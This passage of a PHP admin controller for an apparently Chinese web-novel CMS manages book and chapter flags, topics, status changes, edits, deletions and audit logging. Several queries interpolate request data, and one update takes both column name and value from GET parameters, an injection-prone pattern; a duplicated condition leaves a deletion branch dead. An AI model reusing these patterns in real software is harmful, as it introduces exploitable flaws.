                                sort_admin_audit_flag_record('book.recommendation_changed','book',$v,'isrecommend',$auditBefore,
                                    sort_admin_audit_flag_snapshot($dsql,'book',$v,'isrecommend'),'后台推荐作品。');
                            }
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'isrecommend_0':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                            $auditBefore=sort_admin_audit_flag_snapshot($dsql,'book',$v,'isrecommend');
                            if($dsql->amd("update ay_content set isrecommend=0 where id=$v limit 1")){
                                sort_admin_audit_flag_record('book.recommendation_changed','book',$v,'isrecommend',$auditBefore,
                                    sort_admin_audit_flag_snapshot($dsql,'book',$v,'isrecommend'),'后台取消推荐作品。');
                            }
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'isheadline_1':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                            $auditBefore=sort_admin_audit_flag_snapshot($dsql,'book',$v,'isheadline');
                            if($dsql->amd("update ay_content set isheadline=1 where id=$v limit 1")){
                                sort_admin_audit_flag_record('book.headline_changed','book',$v,'isheadline',$auditBefore,
                                    sort_admin_audit_flag_snapshot($dsql,'book',$v,'isheadline'),'后台将作品设为头条。');
                            }
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'isheadline_0':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                            $auditBefore=sort_admin_audit_flag_snapshot($dsql,'book',$v,'isheadline');
                            if($dsql->amd("update ay_content set isheadline=0 where id=$v limit 1")){
                                sort_admin_audit_flag_record('book.headline_changed','book',$v,'isheadline',$auditBefore,
                                    sort_admin_audit_flag_snapshot($dsql,'book',$v,'isheadline'),'后台取消作品头条。');
                            }
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'zt_0':
	                $list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
		                $xid=get('xid','int');
		                $dd=$dsql->all("select scode from ay_zt where pcode=$xid",1);
		                foreach($dd as $xx){
			                 $scode=$xx['scode'];
		                	$scode_.=$scode.',';
		                }
		                $scode_=trim($scode_,',');
		                if($scode_){
		                	$scode_=$xid.','.$scode_;
		                }else{
		                	$scode_=$xid;
		                }
		                $arr=explode(',',$scode_);
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$x=$dsql->one("select zt from ay_ztlist where id=$v limit 1",1);
                         			$zt=is_array($x) ? ($x['zt'] ?? '') : '';
                        	foreach($arr as $xx){
                        		$x=','.$xx.',';
                        		$zt=str_replace($x,',',$zt);
                        	}
                        		$zt=trim($zt,',');
                            $auditBefore=sort_admin_audit_flag_snapshot($dsql,'book',$v,'zt');
                        		if(!$zt){
                        			$dsql->amd("delete from ay_ztlist where id=$v limit 1");
                                    $auditChanged=$dsql->amd("update ay_content set zt='' where id=$v limit 1");
                        		}else{
                        			$zt=','.$zt.',';
                        			$dsql->amd("update ay_ztlist set zt='$zt' where id=$v limit 1");
                                    $auditChanged=$dsql->amd("update ay_content set zt='$zt' where id=$v limit 1");
                        		}
                            if($auditChanged){
                                sort_admin_audit_flag_record('book.topic_membership_changed','book',$v,'zt',$auditBefore,
                                    sort_admin_audit_flag_snapshot($dsql,'book',$v,'zt'),'后台移除作品的专题归属。');
                            }
                        }
                        success('移除成功！',-1);
                    }else{
                        alert_back('请选择要移除的项目！');
                    }
                    break;
                case 'zt':
	                $go2url=sort_safe_post('go2url');
	                $x=explode('=',$go2url,2);
	                $go2url=$x[1] ?? '';
	                $decoded=base64_decode($go2url,true);
	                $go2url=is_string($decoded)?$decoded:'';
	                $x=explode('.php',$go2url,2);
	                $go2url=$x[1] ?? '';
	                if(!$go2url){
	                	$go2url='?p=/Sort/index';
	                }
	                $go2url=base64_encode($go2url);
	                $this->assign('go2url',$go2url);
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$id_.=$v.',';
                        }
                        $id_=trim($id_,',');
                        $this->assign('id_',$id_);
			            $dd=$dsql->all("select scode,name,pcode from ay_zt where pcode=0 order by sorting asc,scode asc",1);
			            foreach($dd as $xx){
			            	$ii++;
			                $scode=$xx['scode'];
			                $name=$xx['name'];
			                $pcode=$xx['pcode'];
			                $list='<label for="zt'.$ii.'" style="color:red"><input id="zt'.$ii.'" type="checkbox" name="zt_[]" value="'.$scode.'">'.$name.'</label>';
			                if($pcode==0){
			                    $dd=$dsql->all("select scode,name from ay_zt where pcode=$scode order by sorting asc,scode asc",1);
			                    foreach($dd as $xx){
			                    	$ii++;
			                        $scode2=$xx['scode'];
			                        $name2=$xx['name'];
			                        $list.='<label for="zt'.$ii.'"><input id="zt'.$ii.'" type="checkbox" name="zt_[]" value="'.$scode2.'">'.$name2.'</label>';
			                    }
			                }
			                $zt_select.='<div class="ztbox">'.$list.'</div>';
			            }
                        $this->assign('zt_select',$zt_select);
                        $this->display('system/sortzt.html');
                        exit;
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'bjlj_1':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$dsql->amd("update ay_content set bjlj=1 where id=$v limit 1");
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'bjlj_0':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$dsql->amd("update ay_content set bjlj=0 where id=$v limit 1");
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'rdjx_1':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$dsql->amd("update ay_content set rdjx=1 where id=$v limit 1");
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'rdjx_0':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$dsql->amd("update ay_content set rdjx=0 where id=$v limit 1");
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'hrlz_1':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$dsql->amd("update ay_content set hrlz=1 where id=$v limit 1");
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'hrlz_0':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$dsql->amd("update ay_content set hrlz=0 where id=$v limit 1");
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'qljz_1':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$dsql->amd("update ay_content set qljz=1 where id=$v limit 1");
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'qljz_0':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$dsql->amd("update ay_content set qljz=0 where id=$v limit 1");
                        }
                        success('设置成功！',-1);
                    }else{
                        alert_back('请选择要设置的项目！');
                    }
                    break;
                case 'duo':
		        	$list=isset($_POST['list']) && is_array($_POST['list']) ? $_POST['list'] : array();
                    if($list){
                        foreach($list as $k => $v){
                        	if(!is_scalar($v) || !ctype_digit((string)$v) || (int)$v<=0){
                        		continue;
                        	}
                        	$idxxx.=$v.'-';
                        }
                        $idxxx=trim($idxxx,'-');
                        $url='?p=/Sort/duo/'.$idxxx.'/';
                        $xxx='<script>location.href="'.$url.'";</script>';
                        echo $xxx;
                        exit;
                    }else{
                        alert_back('请选择要授权的项目！');
                    }
                    break;
            }
        }
		$id=get('id','int');
		$xid=get('xid','int');
		$field=get('field','var');
		$value=get('value','var');
		if(!$id && !$xid){
			error('传递的参数值错误！',-1);
    	}
		if($field && !is_null($value)){
			if($xid){
				$x='ay_article';
				$idcur=$xid;
				$idx='xid';
			}else{
				$x='ay_content';
				$idcur=$id;
				$idx='id';
			}
			$updateTopic=$idx=='id';
			$auditStatusField=in_array(is_string($field) ? strtolower($field) : '', array('status','ay_article.status'), true);
			$auditBefore=$auditStatusField ? sort_admin_audit_snapshot($dsql,$xid?'chapter':'book',$idcur) : null;
			if($xid && in_array(strtolower($field), array('status', 'ay_article.status'), true)){
				// 普通章沿用原有单条操作。预约章节的审核和撤回不修改作品专题。
				$hasAppointment=sh_chapter_has_appointment_sql();
				$updateTopic=$field=='status' && $dsql->query("select xid from ay_article
					where xid=$xid and status in(0,1,2) and not $hasAppointment limit 1")->fetch_assoc();
				if((string)$value==='1'){
					$o=sh_chapter_approve($dsql,$xid);
				}else if(in_array((string)$value, array('0','2'), true)){
					$o=sh_chapter_withdraw($dsql,$xid,(int)$value);
				}else{
					error('传递的参数值错误！',-1);
				}
			}else{
				$o=$dsql->amd("update $x set $field=$value where $idx=$idcur limit 1");
			}
			if($o){
				if($updateTopic && $field=='status'){
					if($value==0){
						$dsql->amd("delete from ay_ztlist where id=$idcur limit 1");
					}else{
						$x=$dsql->one("select zt from ay_content where id=$idcur limit 1",1);
						$zt=is_array($x) ? ($x['zt'] ?? '') : '';
						if($zt){
							$x1="id,zt";
							$x2="'$idcur','$zt'";
							$dsql->amd("insert into ay_ztlist ($x1) values ($x2)");
						}
					}
	            }
	            if($auditStatusField){
	                if($xid){
	                    $auditAction=(string)$value==='1' ? 'chapter.approved' : 'chapter.withdrawn';
	                    sort_admin_audit_record($dsql,$auditAction,'chapter',$idcur,$auditBefore,
	                        sort_admin_audit_snapshot($dsql,'chapter',$idcur),'后台修改章节审核状态。',array('status'=>(string)$value));
	                }else{
	                    sort_admin_audit_record($dsql,'book.status_changed','book',$idcur,$auditBefore,
	                        sort_admin_audit_snapshot($dsql,'book',$idcur),'后台修改作品审核状态。',array('status'=>(string)$value));
	                }
	            }
				if($idx=='id'){
	            	$x=$dsql->one("select ico from ay_content where id=$idcur limit 1",1);
	            	$ico=is_array($x) ? ($x['ico'] ?? '') : '';
	            	if($ico && strstr($ico,'697.')){
	            		$x=ltrim($ico,'/');
	            		$f=ROOT_PATH.'/'.$x;
						$x=checkhex($f);
						if($x=='1'){
		            		$x=explode('.',$ico);
		            		$ext=end($x);
		            		$x=explode('/',$ico);
		            		$n=end($x);
		            		$ico2=str_replace($n,$idcur.'.'.$ext,$ico);
		            		$dsql->amd("update ay_content set ico='$ico2' where id=$idcur limit 1");
		            		$ico1=ROOT_PATH.'/'.ltrim($ico,'/');
		            		$ico2=ROOT_PATH.'/'.ltrim($ico2,'/');
		            		rename($ico1,$ico2);
						}else if($x=='1'){
							unlink($f);
							$dsql->amd("update ay_content set ico='' where id=$idcur limit 1");
						}
	            	}
	            }
				location(-1);
    		}else{
				error('修改失败！',-1);
    		}
    	}else{
    		error('编辑的内容已经不存在！',-1);
    	}
    }
	public function del(){
		global $dsql;
		$id=get('id','int');
		$xid=get('xid','int');
		if(!$id && !$xid){
			error('传递的参数值错误！',-1);
        }
        if($id){
            $auditBefore=sort_admin_audit_snapshot($dsql,'book',$id);
                $o=$dsql->amd("delete from ay_content where id=$id limit 1");
                if($o){
                sort_admin_audit_record($dsql,'book.deleted','book',$id,$auditBefore,
                    sort_admin_audit_snapshot($dsql,'book',$id),'后台删除作品。');
                        $dsql->amd("delete from ay_ztlist where id=$id limit 1");
        		$x=ROOT_PATH.'/include/chapter_pbcode_xyz/index.php';
        		if(file_exists($x)){
        			$dsql->amd("delete from ay_article where id=$id");
        		}
        		$dsql->amd("delete from ay_697_content where id=$id limit 1");
            	success('删除成功！',-1);
        	}else{
        		error('删除失败...',-1);
        	}
    	}else{
    		$x=$dsql->one("select id from ay_article where xid=$xid limit 1",1);
	      	$id=is_array($x) ? ($x['id'] ?? 0) : 0;
			if(!$id){
				error('章节不存在或已删除！',-1);
			}
            $auditBefore=sort_admin_audit_snapshot($dsql,'chapter',$xid);
                $o=$dsql->amd("delete from ay_article where xid=$xid limit 1");
                if($o){
                sort_admin_audit_record($dsql,'chapter.deleted','chapter',$xid,$auditBefore,
                    sort_admin_audit_snapshot($dsql,'chapter',$xid),'后台删除章节。',array(),$id);
                        $x=$dsql->one("select count(*) from ay_article where id=$id",1);
        		$count=$x['count(*)'];
        		$dsql->amd("update ay_697_content set cjon=0,chapter=$count,update_time=0 where id=$id limit 1");
            	success('删除成功！',-1);
        	}else{
        		error('删除失败...',-1);
        	}
        }
    }
	public function edit(){
		global $dsql;
		require_once dirname(__DIR__,4).'/include/chapter-publish.fun.php';
		$pan=false;
		$xxx='';
		$id=get('id','int');
		$xid=get('xid','int');
		if(!$id && !$xid){
			error('传递的参数值错误！',-1);
    	}

		
		$ucode___=session('ucode');
		if($id){
			$x=$dsql->one("select ucode,mcode,description from ay_content where id=$id limit 1",1);
			if(!is_array($x) || empty($x)){
				error('内容不存在或已删除！',-1);
			}
			$ucode=$x['ucode'] ?? 0;
			$previousSynopsis=(int)($x['mcode'] ?? 0)===18 ? (string)($x['description'] ?? '') : null;
			if($ucode && $ucode!=$ucode___ && !sh_admin_has_full_access()){
				error('本书属于其它责编！',-1);
			}
		}else if($xid){
			$x=$dsql->one("select id from ay_article where xid=$xid limit 1",1);
			$id_=is_array($x) ? ($x['id'] ?? 0) : 0;
			if(!$id_){
				error('章节不存在或已删除！',-1);
			}
			$x=$dsql->one("select ucode from ay_content where id=$id_ limit 1",1);
			$ucode=is_array($x) ? ($x['ucode'] ?? 0) : 0;
			if($ucode && $ucode!=$ucode___ && !sh_admin_has_full_access()){
				error('本书属于其它责编！',-1);
			}
		}

        if($_POST){
        	if($pan){

	    	}else if($id){
	            $scode=sort_safe_gpvar('scode');
	            $subscode=sort_safe_gpvar('subscode');
	            $title=sort_safe_gpvar('title');
	            $titlecolor=sort_safe_gpvar('titlecolor');
	            $subtitle=sort_safe_gpvar('subtitle');
	            $filename=sort_safe_gpvar('filename');
	            $author=sort_safe_gpvar('author');
	            $source=sort_safe_gpvar('source') ?: '本站';
	            $outlink=sort_safe_gpvar('outlink');
	            $date=sort_safe_gpvar('date');
	            $ico=sort_safe_gpvar('ico');
	            if($ico=='/'){
	            	$ico='';
	            }
	            $pics=sort_safe_gpvar('pics');
            $picstitle=isset($_POST['picstitle']) && is_array($_POST['picstitle']) ? $_POST['picstitle'] : array();
            $picstitleSql='';
            foreach($picstitle as $v){
                if(is_scalar($v)){
                    $picstitleSql.=escape_string(strip_tags((string)$v)).',';
                }
            }
            $picstitle=rtrim($picstitleSql,',');
            $content=isset($_POST['content']) && is_scalar($_POST['content']) ? (string)$_POST['content'] : '';
	            $tags=str_replace('，', ',', sort_safe_gpvar('tags'));
	            $keywords=sort_safe_gpvar('keywords');
	            $description=sort_safe_gpvar('description');
	            $status=sort_safe_gpvar('status', 'int');
	            $istop=sort_safe_gpvar('istop', 'int', '', '', 0);
	            $isrecommend=sort_safe_gpvar('isrecommend', 'int', '', '', 0);
	            $isheadline=sort_safe_gpvar('isheadline', 'int', '', '', 0);
	            
	            $gid=sort_safe_gpvar('gid', 'int') ?: 0;
	            $gtype=sort_safe_gpvar('gtype', 'int') ?: 4;
	            $gnote=sort_safe_gpvar('gnote');
	            $jinbi=sort_safe_gpvar('jinbi');
	            $jifen=sort_safe_gpvar('jifen');
	            $visits=sort_safe_gpvar('visits');
	            $likes=sort_safe_gpvar('likes');
	            $oppose=sort_safe_gpvar('oppose');
	            $score=sort_safe_gpvar('score');
	            $zt=sort_safe_gpvar('zt');

				$ucode=sort_safe_gpvar('ucode');

	            if($zt){
	            	$zt=','.$zt.',';
	            }

	            $vip_xxx=sort_safe_gpvar('vip_xxx');
	            
	            if (! $scode) {
	                sh_site_notice_alert_back('内容分类不能为空！');
	            }
	            
	            if (! $title) {
	                sh_site_notice_alert_back('文章标题不能为空！');
	            }
	            
	            if ($filename && ! preg_match('/^[a-zA-Z0-9\-]+$/', $filename)) {
	                // alert_back('内容URL名称只允许字母、数字、横线组成!');
	            }
	            
            if (! $description && $content !== '') {
                $description=escape_string(clear_html_blank(substr_both(strip_tags($content), 0, 150)));
	            }
	            
	            if ($ico) {
	                resize_img(ROOT_PATH . $ico, '', $this->config('ico.max_width'), $this->config('ico.max_height'));
	            }

	            $newSynopsis=$previousSynopsis===null ? null : sort_novel_description($content,$previousSynopsis);
	            $content=str_replace('\\','\\\\',$content);
	            $content=repjin($content);
	            $description=$previousSynopsis===null ? repjin($description) : $newSynopsis;
	            
	            $arr=array(
	                'scode'=>$scode,
	                'subscode'=>$subscode,
	                'title'=>$title,
	                'titlecolor'=>$titlecolor,
	                'subtitle'=>$subtitle,
	                'filename'=>$filename,
	                'author'=>$author,
	                'source'=>$source,
	                'outlink'=>$outlink,
	                'date'=>$date,
	                'ico'=>$ico,
	                'pics'=>$pics,
	                'picstitle'=>$picstitle,
	                'content'=>$content,
	                'tags'=>$tags,
	                'keywords'=>$keywords,
	                'description'=>$description,
	                'status'=>$status,
	                'istop'=>$istop,
	                'isrecommend'=>$isrecommend,
	                'isheadline'=>$isheadline,
	                'gid'=>$gid,
	                'gtype'=>$gtype,
	                'gnote'=>$gnote,
	                'update_user'=>session('username'),
	                'update_time'=>get_datetime(),
	                'jinbi'=>$jinbi,
	                'jifen'=>$jifen,
	                'visits'=>$visits,
	                'likes'=>$likes,
	                'oppose'=>$oppose,
	                'score'=>$score,
	                'zt'=>$zt,
	                'ucode'=>$ucode,
	                'vip_xxx'=>$vip_xxx
	            );
            if($description===null) unset($arr['description']);
            $xxx='';
            foreach($arr as $k => $v){
	            	$xxx.="$k='$v',";
	            }
	            $xxx=rtrim($xxx,',');
				$auditBefore=sort_admin_audit_snapshot($dsql,'book',$id);
				$o=$dsql->amd("update ay_content set $xxx where id=$id limit 1");
				if($o){
					sort_admin_audit_record($dsql,'book.updated','book',$id,$auditBefore,
						sort_admin_audit_snapshot($dsql,'book',$id),'后台修改作品资料。',array('changed_fields'=>array_keys($arr)));
					if($zt){
						$x=$dsql->one("select id from ay_ztlist where id=$id limit 1",1);
						$o=$x['id'];
						if($o){
							$dsql->amd("update ay_ztlist set zt='$zt' where id=$id limit 1");
						}else{
							$x1="id,zt";
							$x2="'$id','$zt'";
							$dsql->amd("insert into ay_ztlist ($x1) values ($x2)");
						}
					}else{
						$dsql->amd("delete from ay_ztlist where id=$id limit 1");
					}
					if($tags){
						$dd=$dsql->all("select tid,tag from ay_taglist where id=$id",1);
						foreach($dd as $xx){
							$tid=$xx['tid'];
							$tag=$xx['tag'];
							$dsql->amd("delete from ay_taglist where tid=$tid and id=$id limit 1");
							$x=$dsql->one("select count(*) from ay_taglist where tag='$tag'",1);
							$o=$x['count(*)'];
							if($o){
								$dsql->amd("update ay_tagindex set total=$o where id=$tid limit 1");
							}else{
								$dsql->amd("delete from ay_tagindex where id=$tid limit 1");
							}
						}
						$arr=explode(',',$tags);
						foreach($arr as $tag){
							$x=$dsql->one("select id from ay_tagindex where tag='$tag' limit 1",1);
							$o=$x['id'];
							if(!$o){
								$time=get_datetime();
								$dsql->amd("insert into ay_tagindex (tag,count,total,create_time) values ('$tag',0,1,'$time')");
								$x=$x=$dsql->one("select id from ay_tagindex where tag='$tag' limit 1",1);
								$o=$x['id'];
							}else{
								$dsql->amd("update ay_tagindex set total=total+1 where id=$o limit 1");
							}
							if($o){
								$dsql->amd("insert into ay_taglist (tid,id,scode,tag) values ('$o','$id','$scode','$tag')");
							}
						}
					}
		            $backurl=sort_safe_gpvar('backurl');
		            if(!$backurl || strstr($backurl,'edit')){
		            	$backurl='?p=/Sort/index/scode/'.$scode;
		            }
		            $backurl=str_replace('&amp;','&',$backurl);
					sh_site_notice_success('修改成功！',$backurl);
	    		}else{
					sh_site_notice_error('修改失败...',-1);
	    		}
	    	}else{
	            $xtitle=sort_safe_gpvar('xtitle');
            $content=isset($_POST['content']) && is_scalar($_POST['content']) ? (string)$_POST['content'] : '';
	            $content=preg_replace('/<(p|P)(.*?)>/','<p>',$content);
	            if (!$xtitle) {
	                sh_site_notice_alert_back('章节名称不能为空！');
	            }

	            $content=str_replace('\\','\\\\',$content);
	            $content=repjin($content);

	            $arr=array(
	                'xtitle'=>$xtitle,
	                'content'=>$content
	            );
	            if(sh_article_updated_at_ready($dsql)){
	                $arr['updated_at']=get_datetime();
	            }
	            foreach($arr as $k => $v){
	            	$xxx.="$k='$v',";
	            }
	            $xxx=rtrim($xxx,',');
				$auditBefore=sort_admin_audit_snapshot($dsql,'chapter',$xid);
				$o=$dsql->amd("update ay_article set $xxx where xid=$xid limit 1");
				if($o){
					sort_admin_audit_record($dsql,'chapter.updated','chapter',$xid,$auditBefore,
						sort_admin_audit_snapshot($dsql,'chapter',$xid),'后台修改章节资料。',array('changed_fields'=>array_keys($arr)));
				}
	            $backurl=sort_safe_gpvar('backurl');
	            if(!$backurl || strstr($backurl,'edit')){
		    		$x=$dsql->one("select id from ay_article where xid=$xid limit 1",1);
		    		$id=$x['id'];
	            	$backurl='?p=/Sort/index/id/'.$id;
	            }
	            $backurl=str_replace('&amp;','&',$backurl);
				sh_site_notice_success('修改成功！',$backurl);
	    	}
        }
        if($pan){

        }else if($id){
    		$x='ay_content';
    		$idcur=$id;
    		$idx='id';
    	}else{
    		$x='ay_article';
    		$idcur=$xid;
    		$idx='xid';
    	}
		$dbarr=$dsql->one("select * from $x where $idx=$idcur limit 1",1);
		if(!is_array($dbarr) || empty($dbarr)){
			error('编辑的内容已经不存在！',-1);
		}
		$contentId=$id ? (int)$id : (int)($dbarr['id'] ?? 0);
		if(!$contentId){
			error('所属作品不存在或已删除！',-1);
		}
		$tagSource=$id ? $dbarr : $dsql->one("select tags from ay_content where id=$contentId limit 1",1);
		if(!is_array($tagSource) || empty($tagSource)){
			error('所属作品不存在或已删除！',-1);
		}
		$tags=$tagSource['tags'] ?? '';
		$tags=trim($tags);
		if(!$tags){
			$dd=$dsql->all("select tag from ay_taglist where id=$contentId",1);
			foreach($dd as $xx){
				$tag=$xx['tag'];
				$tag=strip_tags($tag);
				$tag=trim($tag);
				if($tag){
					$tags.=$tag.',';
				}
			}
			$tags=trim($tags,',');
			if($tags){
				$dsql->amd("update ay_content set tags='$tags' where id=$contentId limit 1");
				$dbarr['tags']=$tags;
			}
		}
		if($pan){

		}else if($id){
			$scode=$dbarr['scode'];
			$mcode=$dbarr['mcode'];
			if((int)$mcode===18){
				$dbarr['description']=htmlspecialchars(sh_book_description_text($dbarr['description'] ?? '',true),ENT_QUOTES | ENT_SUBSTITUTE,'UTF-8');
			}
			$dd=$dsql->all("select scode,name from ay_content_sort where pcode=0 order by id asc",1);
			foreach($dd as $xx){
				$scodecur=$xx['scode'];
				$namecur=$xx['name'];
				if($scodecur==$scode){
					$c=' selected="selected"';
					$loc01='
					&nbsp;&gt;&nbsp;
					<a href="?p=/Sort/index/scode/'.$scodecur.'">'.$namecur.'</a>';
				}else{
					$c='';
				}
				$navxxx.='<option value="'.$scodecur.'"'.$c.'>'.$namecur.'</option>';
				if($mcode!=18){
					$dd=$dsql->all("select scode,name from ay_content_sort where pcode=$scodecur order by id asc",1);
					foreach($dd as $xx){
						$scodesub=$xx['scode'];
						$namesub=$xx['name'];
						if($scodesub==$scode){
							$c=' selected="selected"';
                            $x=$dsql->one("select name from ay_content_sort where scode=$scodecur limit 1",1);
                            $x=is_array($x) ? ($x['name'] ?? '') : '';
							$loc01='
							&nbsp;&gt;&nbsp;
							<a href="?p=/Sort/index/scode/'.$scodecur.'">'.$x.'</a>';
							$loc02='
							&nbsp;&gt;&nbsp;
							<a href="?p=/Sort/index/scode/'.$scodesub.'">'.$namesub.'</a>';
						}else{
							$c='';
						}
						$navxxx.='<option value="'.$scodesub.'"'.$c.'>&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;'.$namesub.'</option>';
					}
				}
			}


			$ucode=$dbarr['ucode'];
			$dd=$dsql->all("select ucode,username,realname from ay_user order by ucode asc",1);
			foreach($dd as $xx){
				$ucodecur=$xx['ucode'];
				$usernamecur=$xx['username'];
				$realnamecur=$xx['realname'];
				if($ucodecur==$ucode){
					$c=' selected="selected"';
				}else{
					$c='';
				}
				$zbxxx.='<option value="'.$ucodecur.'"'.$c.'>'.$usernamecur.'（'.$realnamecur.'）</option>';
			}


			$loccur='
	    	'.$loc01.'
	    	'.$loc02.'
	    	&nbsp;&gt;&nbsp;
	    	修改&nbsp;“<a href="?p=/Sort/edit/id/'.$id.'">'.$dbarr['title'].'</a>”';
	    	$this->assign('groups', model('admin.member.MemberGroup')->getSelect());
	    	$content=$dbarr['content'];
	        $content=escape_string($content);
	        $dbarr['content']=$content;

	        $zt=$dbarr['zt'];
            $dd=$dsql->all("select scode,name,pcode from ay_zt where pcode=0 order by sorting asc,scode asc",1);
            foreach($dd as $xx){
                $scode2=$xx['scode'];
                $name2=$xx['name'];
                $pcode2=$xx['pcode'];
                if(strstr($zt,','.$scode2.',')){
                    $s=' selected="selected"';
                }else{
                    $s='';
                }
                $zt_select.='<option value="'.$scode2.'"'.$s.'>'.$name2.'</option>';
                if($pcode2==0){
                    $dd=$dsql->all("select scode,name from ay_zt where pcode=$scode2 order by sorting asc,scode asc",1);
                    foreach($dd as $xx){
                        $scode3=$xx['scode'];
                        $name3=$xx['name'];
		                if(strstr($zt,','.$scode3.',')){
		                    $s=' selected="selected"';
		                }else{
		                    $s='';
		                }
                        $zt_select.='<option value="'.$scode3.'"'.$s.'>　　'.$name3.'</option>';
                    }
                }
            }
            $this->assign('zt_select',$zt_select);
		}else{
			$id=$dbarr['id'];
			$content=$dbarr['content'];

			if(strstr($content,'http')){
				$x=mb_substr($content,0,1);
				if($x!='h'){
					$content=str_replace('http','htttp',$content);
					$content=sbyouNet_Body($xid,$content);
					$content=str_replace('htttp','http',$content);
				}else{
					$content=sbyouNet_Body($xid,$content,$jsonline);
				}
			}else{
				$content=sbyouNet_Body($xid,$content);
			}

	        // $content=escape_string($content);
	        // $content=decode_slashes($content);

			$content = html_entity_decode($content, ENT_QUOTES | ENT_HTML5, 'UTF-8');
			$content = htmlspecialchars($content, ENT_QUOTES, 'UTF-8');


	        if(strstr($content,'内容缺失，稍后重试')){
	        	$content='';
	        }
			$dbarr['content']=$content;
			$x=$dsql->one("select scode,title from ay_content where id=$contentId limit 1",1);
			if(!is_array($x) || empty($x)){
				error('内容不存在或已删除！',-1);
			}
			$dbarr['title']=$x['title'] ?? '';
			$scodecur=$x['scode'] ?? 0;
			$x=$dsql->one("select name from ay_content_sort where scode=$scodecur limit 1",1);
			$namecur=is_array($x) ? ($x['name'] ?? '') : '';
			$loccur='
			&nbsp;&gt;&nbsp;
			<a href="?p=/Sort/index/scode/'.$scodecur.'">'.$namecur.'</a>
			&nbsp;&gt;&nbsp;
			<a href="?p=/Sort/index/id/'.$dbarr['id'].'">'.$dbarr['title'].'</a>
			&nbsp;&gt;&nbsp;
			修改&nbsp;“<a href="?p=/Sort/edit/xid/'.$xid.'">'.$dbarr['xtitle'].'</a>”';
		}
    	$loc='
    	<a href="?p=/ContentSort/index"><i class="fa fa-home"></i>栏目管理</a>
    	'.$loccur;
		$pbstr='loc,idcur,idx,navxxx,pan,zbxxx';
		$pbstr=explode(',',$pbstr);
		foreach($pbstr as $v){
			$pbarr[ $v ]=$$v ?? null;
		}
		$this->assign('pbarr',$pbarr);
		$this->assign('dbarr',$dbarr);
		$this->display('system/sortedit.html');
    }
	public function add(){
		global $dsql,$allletter;
		require_once dirname(__DIR__,4).'/include/chapter-publish.fun.php';
		$xxx='';
		$x01='';
		$x02='';
		$fn='';
		$id=0;
		$zt_select='';
		$loc01='';
		$loc02='';
		$loc03='';
		$navxxx='';
		$navxxx2='';
